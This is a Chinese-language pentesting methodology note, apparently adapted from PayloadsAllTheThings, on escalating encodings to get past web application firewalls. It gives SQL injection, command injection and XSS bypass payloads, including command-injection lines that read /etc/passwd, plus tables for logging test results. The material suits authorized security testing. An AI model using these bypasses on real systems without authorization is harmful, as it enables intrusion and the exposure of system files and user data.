derived_from: swisskyrepo/PayloadsAllTheThings@08ea40e77db3f42ef8f20c65196f3936a19b6c86
上游路径：`kb/upstream/patt/SQL Injection/README.md`（`Generic WAF Bypass`）、`kb/upstream/patt/Command Injection/README.md`（`Filter Bypasses`）、`kb/upstream/patt/XSS Injection/3 - XSS Common WAF Bypass.md`

# 编码梯与 WAF 绕过

原则：编码是为了穿过过滤器，不是为了改语义。每级变换都先在无害探针上验证，通了再换真实载荷；被拦不是结论，是待绕过的状态。

## 编码梯

| 级 | 变换 | 典型写法 | 先验条件 |
|---|---|---|---|
| L0 | 原样 | `' AND 1=1-- -` | 必留基线 |
| L1 | URL 单次 / 双次 | `%27` → `%2527` | 参数走 query 或 `application/x-www-form-urlencoded` |
| L2 | 大小写与注释切分 | `UnIoN/**/SeLeCt`、`un/**/ion` | 关键字黑名单 |
| L3 | 等价替换 | 空格 → `/**/`、`+`、`%09`、`%0a`、`${IFS}`；`=` → `LIKE`/`IN`/`BETWEEN` | 空格、等号、逗号被过滤 |
| L4 | Unicode / 全角 / overlong | `％27`、`%c0%a7`、`%uff07` | 存在多次解码或规范化差异 |
| L5 | 参数污染与数组化 | `PARAM=1&PARAM=PAYLOAD`、`PARAM[]=PAYLOAD`、JSON 重复键 | 校验层与使用层取值不一致 |
| L6 | 传输层变形 | `Transfer-Encoding: chunked`、`Content-Type` 切换、参数挪位置 | 只校验单一位置或单一编码 |

每级记 `encoding` 字段，方便复盘「哪级开始失效」。

## SQL 类

```sql
-- 空格被封
'/**/AND/**/1=1-- -
'%09AND%091=1-- -
'%0aAND%0a1=1-- -
-- 逗号被封（MySQL）
' UNION SELECT * FROM (SELECT 1)a JOIN (SELECT 2)b-- -
-- 等号被封
' AND 1 LIKE 1-- -
' AND 1 BETWEEN 0 AND 2-- -
-- 关键字被封：大小写 + 注释 + 等价函数
' AND SLEEP/**/(5)-- -
' AND BENCHMARK(5000000,MD5(1))-- -
-- 引号被封时走数值型或 hex
1 AND 1=1
' AND 0x31=0x31-- -
```

判定：同级多次变换后布尔对仍稳定 → 绕过成立；只有 403/406/501 变化 → 记为被拦。

## 命令注入类

```bash
;${IFS}id
;cat${IFS}/etc/passwd
;{cat,/etc/passwd}
;c'a't</etc/passwd
;c\at</etc/passwd
;cat$IFS$9/etc/passwd
;echo$IFS$((1))$IFS
;$(printf${IFS}'\x69\x64')
;`printf${IFS}id`
;id%0a
;id%0d%0a
;${PATH:0:1}bin${PATH:0:1}id
;/???/???
```

要点：反引号与 `$( )` 是两套语义；`%0a` 在 header 注入面比 `;` 更常通；通配符 `/?i?/id` 可绕字符黑名单；引号插入法对单层过滤最有效。

## XSS 类

```html
<ScRiPt>alert(1)</sCrIpT>
<img src=x onerror=alert(1)>
<svg/onload=alert(1)>
<details open ontoggle=alert(1)>
<a href="java&#x73;cript:alert(1)">x</a>
<img src=x onerror=eval(atob('YWxlcnQoMSk='))>
<iframe srcdoc="&lt;script&gt;alert(1)&lt;/script&gt;">
```

要点：标签与属性大小写、实体编码、`%0a` 断行、事件属性替代 `<script>`、`atob` 规避关键字匹配；被 CSP 拦时先读策略再找 `unsafe-inline`/白名单域。

## 参数污染与解析差异

| 场景 | 写法 | 预期差异 |
|---|---|---|
| 校验层取第一个、使用层取最后一个 | `q=safe&q=PAYLOAD` | 过滤器看 `safe`，业务用 `PAYLOAD` |
| 数组化绕过标量校验 | `q[]=PAYLOAD`、`q[0]=PAYLOAD` | 类型判断走 else 分支 |
| JSON 重复键 | `{"q":"safe","q":"PAYLOAD"}` | 解析器取后者，校验取前者 |
| 类型混淆 | `{"id":"1"}` → `{"id":1}` → `{"id":{"$ne":1}}` | 严格比较被跳过 |
| 编码混用 | `%2527`、`%uff07` | 只解一次的实现漏掉二次解码 |

这类差异要单独记证据：同一参数两种键序/两种编码的响应差异，是「解析不一致」的证明，不是随机波动。

## 判定与记录

| 信号 | 含义 | 动作 |
|---|---|---|
| 403 / 406 / 501 / 自定义拦截页 | 请求被安全设备拦 | 记 `blocked`，上编码梯，≥3 级仍拦转 `skipped(blocked-by-waf)` |
| 200 但内容被替换（关键字被删/转义） | 过滤而非拦截 | 记 `filtered`，试等价替换与注释切分 |
| 200 且载荷原样返回 | 未过滤 | 直接进语义验证（是否执行/求值） |
| 400 且含解析器错误 | 到达后端 | 优先按报错定型，别再加编码 |
| 连接重置 / 超时 | 可能是 IPS 阻断 | 降速重试 2 次，仍失败记 `unreachable` |

## 纪律

1. 编码只升不跳；跳级失败时难以判断是过滤器强还是语义错。
2. 真实载荷前必跑无害探针（`1=1`、`id`、`alert(1)`）。
3. 每级留 `req.http` + `resp.http`，403 页面也要存，它证明「尝试过且被拦」。
4. 拦截页指纹（`Server`、错误字号、自定义 header）记入证据，便于下次一眼识别。
5. 不为了绕过而放大强度：不加并发、不做变长 payload 轰炸、不触发 WAF 封禁阈值。
